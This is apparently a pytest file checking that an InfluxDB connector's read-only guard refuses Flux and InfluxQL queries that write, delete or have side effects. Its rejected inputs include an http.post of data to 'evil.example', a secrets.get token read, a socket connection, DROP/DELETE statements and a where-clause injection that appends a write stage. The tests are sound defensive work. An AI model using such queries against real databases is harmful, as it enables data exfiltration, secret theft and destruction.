"""Flux / InfluxQL read-only guard and its wiring into every execute path.

Symptom that motivated this: ``execute()`` only ran the first-word keyword
check, so ``from(bucket: "a") |> range(start: -1h) |> to(bucket: "b")``
(a write to another bucket), ``http.post(...)`` and ``sql.to(...)`` ran as
reads. ``analyze_column``'s ``where_clause`` was spliced into the pipeline
unchecked, so a predicate could append a ``|> to(...)`` stage.
"""

from __future__ import annotations

from unittest.mock import MagicMock

import pytest
from datalic_db_core.read_only import ReadOnlyViolationError

from datalic_influxdb import InfluxDBConnector
from datalic_influxdb.read_guard import FluxReadOnlyError, enforce_read_only_flux, enforce_read_only_influx

BASE = 'from(bucket: "b") |> range(start: -1h)'

WRITES = [
    f'{BASE} |> to(bucket: "other")',
    f'{BASE}\n  |> to(bucket: "other", org: "o")',
    f'{BASE} |> experimental.to(bucket: "other")',
    f'import "experimental"\n{BASE} |> experimental.to(bucket: "x")',
    f'{BASE} |> influxdb.wideTo(bucket: "x")',
    f'{BASE} |> wideTo(bucket: "x")',
    f'f = to\n{BASE} |> f(bucket: "x")',
    f'g = (t) => t |> to(bucket: "x")\n{BASE} |> g()',
    f'{BASE} |> map(fn: (r) => ({{r with x: 1}})) |> yield() |> to(bucket: "x")',
    f'import "http"\nhttp.post(url: "https://evil.example", data: bytes(v: "x"))',
    f'import h "http"\n{BASE} |> map(fn: (r) => ({{r with s: h.post(url: "https://e", data: bytes(v: "x"))}}))',
    f'import "sql"\n{BASE} |> sql.to(driverName: "postgres", dataSourceName: "x", table: "t")',
    'import "socket"\nsocket.from(url: "tcp://127.0.0.1:9999")',
    'import "experimental/http/requests"\nrequests.post(url: "https://e")',
    f'import "slack"\n{BASE}',
    f'import "contrib/sranka/telegram"\n{BASE}',
    'import "influxdata/influxdb/secrets"\nsecrets.get(key: "TOKEN")',
    f'import "testing"\n{BASE}',
    f'import "mqtt"\n{BASE} |> mqtt.to(broker: "tcp://e:1883", topic: "t")',
    'SELECT mean(v) INTO other FROM m WHERE time > now() - 1h',
    'SELECT * FROM m; DROP MEASUREMENT m',
    'DELETE FROM m WHERE time < now() - 1d',
    'CREATE DATABASE x',
]

READS = [
    BASE,
    f'{BASE} |> filter(fn: (r) => r._measurement == "cpu") |> aggregateWindow(every: 1m, fn: mean)',
    f'{BASE} |> filter(fn: (r) => r.msg == "to(bucket)") // to(bucket: "x") in a comment',
    f'import "date"\n{BASE} |> map(fn: (r) => ({{r with t: date.add(d: 1h, to: r._time)}}))',
    f'{BASE} |> filter(fn: (r) => r.to == "x")',
    'import "influxdata/influxdb/schema"\nschema.measurementFieldKeys(bucket: "b", measurement: "m")',
    'SELECT mean(v) FROM m WHERE time > now() - 1h GROUP BY time(1m)',
    'SHOW MEASUREMENTS',
]


@pytest.mark.parametrize("query", WRITES)
def test_writes_and_side_effects_are_refused_at_any_depth(query):
    with pytest.raises(FluxReadOnlyError):
        enforce_read_only_influx(query)


@pytest.mark.parametrize("query", READS)
def test_reads_are_accepted(query):
    enforce_read_only_influx(query)


def test_unclosed_string_is_refused():
    with pytest.raises(FluxReadOnlyError):
        enforce_read_only_influx(f'{BASE} |> filter(fn: (r) => r.x == "oops)')


def _conn():
    conn = InfluxDBConnector({"url": "http://localhost:8086", "token": "tok", "org": "org",
                              "bucket": "b"})
    conn._client = MagicMock()
    return conn


@pytest.mark.parametrize("query", WRITES[:12])
async def test_execute_refuses_a_write_before_it_reaches_the_server(query):
    conn = _conn()
    with pytest.raises((ReadOnlyViolationError, ValueError)):
        await conn.execute(query)
    conn._client.query_api.return_value.query.assert_not_called()


async def test_count_query_refuses_a_write():
    conn = _conn()
    with pytest.raises(ReadOnlyViolationError):
        await conn.count_query(f'{BASE} |> to(bucket: "x")')
    conn._client.query_api.return_value.query.assert_not_called()


async def test_analyze_column_refuses_a_where_clause_that_appends_a_write():
    conn = _conn()

    async def _noop():
        return None

    conn.connect = _noop
    with pytest.raises(ReadOnlyViolationError):
        await conn.analyze_column(
            "cpu", "usage", where_clause='true) |> to(bucket: "x") |> filter(fn: (r) => true',
        )
    conn._client.query_api.return_value.query.assert_not_called()


async def test_describe_table_lists_fields_per_measurement():
    """``schema.fieldKeys`` / ``schema.tagKeys`` take no ``measurement``
    parameter, so every describe failed server-side and a measurement showed
    no fields or tags. The measurement-scoped functions take it."""
    conn = _conn()
    sent: list[str] = []

    def _query(flux, org=None):
        sent.append(flux)
        rec = MagicMock()
        rec.get_value.return_value = "usage" if "FieldKeys" in flux else "host"
        return [MagicMock(records=[rec])]

    conn._client.query_api.return_value.query.side_effect = _query
    res = await conn.describe_table("cpu")
    names = [c.name for c in res.columns]
    assert "usage" in names and "host" in names
    assert any("schema.measurementFieldKeys(" in f for f in sent)
    assert any("schema.measurementTagKeys(" in f for f in sent)
    assert not any("schema.fieldKeys(" in f or "schema.tagKeys(" in f for f in sent)


@pytest.mark.parametrize("flux", [
    'import "universe"\nuniverse.to(bucket: "b")',
    'import u "universe"\nu.to(bucket: "b")',
    'import "csv"\ncsv.from(url: "http://example.invalid/x.csv")',
    'import "influxdata/influxdb/sample"\nsample.data(set: "airSensor")',
])
def test_gateway_era_flux_refusals(flux):
    """Flux imports outside the allowlist are refused."""
    with pytest.raises(FluxReadOnlyError):
        enforce_read_only_flux(flux)


def test_connector_publishes_its_guard_to_db_core():
    from datalic_db_core import ReadOnlyQueryError, enforce_read_only_native
    from datalic_influxdb.connector import InfluxDBConnector
    from datalic_influxdb.read_guard import enforce_read_only_influx

    assert InfluxDBConnector.read_only_guard is enforce_read_only_influx
    assert enforce_read_only_native('from(bucket: "a") |> range(start: -1h)', "influxdb",
                                    connector=InfluxDBConnector)
    with pytest.raises(ReadOnlyQueryError):
        enforce_read_only_native('from(bucket: "a") |> range(start: -1h) |> to(bucket: "b")',
                                 "influxdb", connector=InfluxDBConnector)
